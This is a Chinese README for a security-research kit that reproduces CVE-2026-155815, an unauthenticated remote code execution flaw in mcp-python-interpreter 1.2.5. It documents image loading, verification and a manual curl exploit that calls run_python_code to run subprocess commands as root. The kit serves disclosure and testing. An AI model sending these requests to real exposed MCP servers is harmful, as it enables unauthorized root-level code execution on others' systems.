# mcp-python-interpreter 1.2.5 —— 复现镜像 + CVE-2026-155815 复现交付

本目录是交付根目录。包含一个基于上游 `mcp-python-interpreter` **1.2.5**（GitHub tag `v1.2.5`，
commit `0e7b72b901bab9a245865e0e334d4e8c6bee1699`）及其 **上游 Dockerfile 默认配置** 的复现镜像
（`role=repro`）与一条漏洞复现三件套（PoC / PCAP / 报告）：

- 种子 `CVE-2026-155815`（CWE-306，CVSS 3.1 **9.8 CRITICAL**）：MCP HTTP 传输（`streamable-http` 默认，
  `sse` 亦可）绑定 `0.0.0.0:8000` 且**无任何认证**，暴露 `run_python_code` 工具；该工具用 `eval()/exec()`
  在服务器进程中执行调用方传入的 Python（完整 builtins）。任何未认证网络客户端可完成 MCP 握手并
  以服务器进程权限（镜像默认 root）执行任意代码。

- 交付契约：`MANIFEST.json`（镜像 digest、tar_sha256/tar_bytes、CVE 条目、nonce、PCAP 绑定）
- 漏洞报告：`REPORT-CVE-2026-155815.md`
- PoC：`poc/cve-2026-155815.py`
- 证据：`evidence/CVE-2026-155815.pcap`、`evidence/SHA256SUMS`、`evidence/MAP.tsv`
- 文档：`docs/CVE-2026-155815-nvd-candidates.md`（NVD/CVE.org 扩展检索：候选 1 条 `CVE-2026-75858`
  因 `av-not-network` 跳过，已选 0 条）

## 状态

<!-- STATUS:BEGIN -->
| CVE | 结论 | 帧数 | PCAP | POC | 报告 | 证据 |
|---|---|---|---|---|---|---|
| CVE-2026-155815 | PASS | 86 | evidence/CVE-2026-155815.pcap | poc/cve-2026-155815.py | REPORT-CVE-2026-155815.md | mcp-python-interpreter 1.2.5 上游 Dockerfile 默认镜像(streamable-http 0.0.0.0:8000)：未认证 POST /mcp initialize→tools/list→tools/call run_python_code，服务器进程以 uid=0 执行代码回显 NONCE=RV-7ba568f19a32db5d8685c63b、ID=uid=0(root)、PASSWD=root:x:0:0:root，并在 /tmp 写入 written-by-RV-7ba568f19a32db5d8685c63b 后由第二次 tools/call 读回；对照：未知工具返回 Unknown tool、read_file /etc/passwd 被工作目录守卫拒绝 |

总计 1 条：PASS=1 FAIL=0 UNVERIFIED=0
<!-- STATUS:END -->

## 导入镜像

```bash
# 1) 校验交付的 tar（校验和以 MANIFEST.json 的 tar_sha256 / tar_bytes 为准）
sha256sum *.tar
python3 -c "import json;m=json.load(open('MANIFEST.json'));i=m['image'];print(i['tar_sha256'], i['tar_bytes'], i['digest'])"

# 2) 导入
docker load -i mcp-python-interpreter_1.2.5.tar
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep 'mcp-python-interpreter:1.2.5$' | head -1)
echo "$IMG"
docker image inspect --format '{{.Id}}' "$IMG"   # 应等于 MANIFEST 的 image.digest
```

说明：本地构建标签带本机私有命名空间前缀（见 `docker images` 输出与 tar 内 RepoTags），MANIFEST 的
`image.tag` 只记录 `mcp-python-interpreter:1.2.5` 这段仓库名:版本，导入后按上面的 `grep` 取实际镜像名即可。

## 镜像构成（与上游差异）

- 上游 `Dockerfile` 原样双阶段构建（`python:3.12-slim`），**仅将两处 `FROM` 改为经本机镜像加速器拉取**，
  以及去掉仅用于语法前端的 `# syntax=docker/dockerfile:1.6` 行；其余 `ENV` / `CMD` / `EXPOSE` / 安装步骤逐行一致。
- 镜像默认环境变量（关键，来自上游 Dockerfile）：
  `MCP_TRANSPORT=streamable-http`、`MCP_HOST=0.0.0.0`、`MCP_PORT=8000`、
  `MCP_DISABLE_DNS_REBINDING_PROTECTION=true`。`WORKDIR /work`，`CMD ["mcp-python-interpreter"]`，未设 `USER`（进程为 root）。
- `pyproject.toml` 依赖 `mcp>=1.8.0,<3`，本次构建解析到 **mcp 2.4.0**（镜像内 `pip freeze` 可查）。

## 启动与访问

镜像默认即「streamable-http 0.0.0.0:8000、无认证」；不需要任何额外配置或环境变量：

```bash
docker run -dP --name mcp150815-target "$IMG"      # -P 每次随机映射端口
PORT=$(docker port mcp150815-target 8000/tcp | head -1 | sed 's/.*://')
echo "$PORT"
```

MCP 端点为 `POST http://127.0.0.1:$PORT/mcp`（`Content-Type: application/json`，
`Accept: application/json, text/event-stream`）。`GET /` 返回 404，`GET /mcp` 返回 405（`allow: POST`），均属正常。

一键动态验证（抓包 + nonce 绑定 + 回写 MANIFEST）：

```bash
bash <kit>/scripts/repro-verify.sh poc/cve-2026-155815.py \
    --target "http://127.0.0.1:$PORT" --cve CVE-2026-155815 \
    --capture-port "$PORT" --iface lo --update-manifest --project "$PWD"
```

手工最小复现（无认证头）：

```bash
# initialize
curl --noproxy '*' -sS -X POST "http://127.0.0.1:$PORT/mcp" \
  -H 'Content-Type: application/json' -H 'Accept: application/json, text/event-stream' \
  -d '{"jsonrpc":"2.0","id":1,"method":"initialize","params":{"protocolVersion":"2024-11-05","capabilities":{},"clientInfo":{"name":"probe","version":"1"}}}'
# tools/call run_python_code
curl --noproxy '*' -sS -X POST "http://127.0.0.1:$PORT/mcp" \
  -H 'Content-Type: application/json' -H 'Accept: application/json, text/event-stream' \
  -d '{"jsonrpc":"2.0","id":3,"method":"tools/call","params":{"name":"run_python_code","arguments":{"code":"__import__(\"subprocess\").check_output([\"id\"]).decode()","execution_mode":"inline"}}}'
```

访问宿主机映射端口务必带 `--noproxy '*'`（或像 PoC 那样显式禁用代理）。

## 默认凭据

**无认证**——镜像不带任何认证机制（无 token / API key / 用户体系）。这是被复现的漏洞本身，而不是配置遗漏。

## 已知现象（非缺陷，避免误判镜像坏了）

1. **`GET /` 404、`GET /mcp` 405**：MCP 端点是 POST JSON-RPC；GET 不属于协议，属正常现象。
2. **`serverInfo.version` 为空串**：mcp 2.4.0 下 `MCPServer("python-interpreter")` 未传 version，握手响应中
   `serverInfo={"name":"python-interpreter","version":""}`，正常。
3. **抓包可能 0 帧**：验证器在 PoC 退出后立即停止 dumpcap；若 PoC 没有预热/收尾延迟，请求可能来不及落盘。
   交付 PoC 已在开头 `time.sleep(0.6)`、结束前 `time.sleep(1.5)`。若自写 PoC 复跑出现 `capture 0 帧`，
   加延迟或手工 `capture-pcap.sh start` 后再跑。
4. **PyPI 上查不到 1.2.4 / 1.2.5**：2026-12-22 实测 PyPI 仅列 `1.1` 与 `1.2.3`（`1.2.4`/`1.2.5` 为 404）；
   本镜像用 GitHub tag `v1.2.5` 源码构建（与 CVE 参考链接同一个 commit）。
5. **DNS rebinding 保护开关在当前 SDK 下无差别**：mcp 2.4.0 仅当监听地址是 loopback（127.0.0.1/localhost/::1）
   才自动启用 Host 校验；上游 Dockerfile 绑定 `0.0.0.0`，因此 `MCP_DISABLE_DNS_REBINDING_PROTECTION=false` 也
   不改变「任意 Host 被接受」的结果（详见报告 §7.2）。用旧版 mcp 1.x 时该环境变量会有 421 差异。
6. **容器以 root 运行**：上游 Dockerfile 未设 `USER`，容器内进程 uid=0。

## 安全声明（必读）

该镜像**默认无认证地暴露一个可执行任意 Python 代码的 MCP HTTP 服务**（绑定 `0.0.0.0:8000`），且进程为 root。
`docker run -P` 会把端口发布到宿主机所有接口。**仅在隔离的本地实验网络使用，严禁暴露公网、办公网或任何不可信网络。**
用完及时 `docker rm -f mcp150815-target`。

## 这个交付不展示什么（边界）

- 不展示「认证对照」：产品没有任何认证功能，无「正确凭据通过/错误凭据拒绝」的对照；对照是未触发路径
  （未知工具被拒、`read_file` 被工作目录守卫拒绝）。
- 不展示容器逃逸或宿主影响：PoC 只证明服务器进程权限内的代码执行（容器内 root）。
- 不展示 mcp 1.x 下的 DNS rebinding Host 校验行为（本镜像解析到 mcp 2.4.0）。
- 不覆盖 1.2.4 与其他工具的远程滥用；`sse` 传输做过手工验证（报告 §6）但未进交付 PCAP。

## 目录

- `MANIFEST.json` —— 交付契约（镜像 digest/tar、CVE 条目、nonce、PCAP sha256/帧数）
- `REPORT-CVE-2026-155815.md` —— 漏洞复现报告（结论/环境/步骤/证据/对照/边界）
- `poc/cve-2026-155815.py` —— 可独立运行的 PoC（末行 `REPRO_VERDICT:`）
- `evidence/CVE-2026-155815.pcap` + `SHA256SUMS` + `MAP.tsv`
- `docs/CVE-2026-155815-nvd-candidates.md` —— 扩展检索候选文档
- `mcp-python-interpreter_1.2.5.tar` —— 镜像交付物（校验以 MANIFEST 的 `tar_sha256`/`tar_bytes` 为准）
